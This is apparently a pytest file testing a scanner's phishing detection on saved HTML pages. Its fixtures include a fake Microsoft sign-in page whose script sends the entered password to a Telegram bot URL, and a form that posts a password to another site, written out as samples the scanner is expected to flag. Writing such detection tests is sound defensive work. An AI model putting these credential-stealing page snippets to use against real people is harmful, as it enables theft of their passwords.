"""Phishing pages: a local page that asks for a password and sends it away. Harmless samples."""
import pytest

from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine


@pytest.fixture(scope="module")
def scanner():
    return Scanner(YaraEngine(community=False))


def scan(scanner, tmp_path, name, data):
    p = tmp_path / name
    p.write_bytes(data)
    return scanner.scan_file(p)


FORM = b"""<html><head><title>Sign in to your account</title></head><body><h1>Microsoft</h1>
<input type="email" id="e"><input type="password" id="p"><button onclick="go()">Sign in</button>
<script>%s</script></body></html>"""


def test_password_to_telegram_bot_is_high(scanner, tmp_path):
    js = (b'function go(){fetch("https://api.telegram.org/bot123:ABC/sendMessage?chat_id=1&text="'
          b'+document.getElementById("p").value)}')
    rep = scan(scanner, tmp_path, "Invoice_Remittance.html", FORM % js)
    [f] = [f for f in rep.findings if f.source == "phishing"]
    assert f.severity == 4 and "api.telegram.org/bot" in f.detail and "looks like" in f.detail
    assert rep.verdict != "clean"


def test_password_posted_to_another_site_is_med(scanner, tmp_path):
    page = (b'<html><body><form method="post" action="https://login-check.example.net/p.php">'
            b'<input name="u"><input type="password" name="pw"><input type="submit"></form></body></html>')
    rep = scan(scanner, tmp_path, "Voicemail.htm", page)
    assert [(f.title, f.severity) for f in rep.findings if f.source == "phishing"] == [
        ("Saved web page asks for a password and sends it to another site", 3)]


@pytest.mark.parametrize("page", [
    # A sign-in page that posts to a relative address (a saved copy of a site's own page).
    b'<form action="/login" method="post"><input type="password" name="p"></form>',
    # A remote form without a password field.
    b'<form action="https://example.com/search"><input name="q"></form>',
    # Script sending data, but no password field.
    b'<script>fetch("https://api.example.com/stats")</script>',
])
def test_ordinary_pages_are_quiet(scanner, tmp_path, page):
    rep = scan(scanner, tmp_path, "page.html", b"<html><body>" + page + b"</body></html>")
    assert not [f for f in rep.findings if f.source == "phishing"]
